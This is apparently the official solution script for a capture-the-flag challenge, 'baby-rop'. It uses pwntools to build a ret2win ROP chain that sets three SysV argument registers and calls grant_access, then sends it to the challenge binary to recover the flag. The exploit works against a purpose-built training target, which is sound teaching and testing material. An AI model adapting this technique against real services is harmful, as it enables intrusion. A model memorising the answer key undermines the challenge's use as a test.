#!/usr/bin/env python3
"""Official solution for baby-rop (ret2win with SysV arguments)."""

import argparse
import re
from pathlib import Path

from pwn import ELF, ROP, context, p64, process, remote

HERE = Path(__file__).resolve().parent
BINARY = HERE.parent / "files" / "baby-rop"
FLAG_RE = re.compile(rb"SSL_CTF\{[a-z0-9]+\}")
RET_OFFSET = 72


def build_payload(binary: Path = BINARY) -> bytes:
    elf = ELF(str(binary), checksec=False)
    context.binary = elf
    rop = ROP(elf)
    rop.rdi = 0x1337
    rop.rsi = 0xC0FFEE
    rop.rdx = 0xDEADBEEF
    rop.call(elf.symbols["grant_access"])
    align = p64(elf.symbols["helper_d"])
    return b"A" * RET_OFFSET + align + rop.chain()


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host")
    parser.add_argument("--port", type=int, default=9102)
    parser.add_argument("--binary", type=Path, default=BINARY)
    args = parser.parse_args()

    context.log_level = "error"
    payload = build_payload(args.binary)

    if args.host:
        io = remote(args.host, args.port)
    else:
        io = process(str(args.binary), cwd=str(args.binary.parent.parent / "app"))

    io.sendline(payload)
    output = io.recvall(timeout=5)
    io.close()

    match = FLAG_RE.search(output)
    if not match:
        raise SystemExit(f"flag not found in output:\n{output!r}")
    print(match.group().decode())


if __name__ == "__main__":
    main()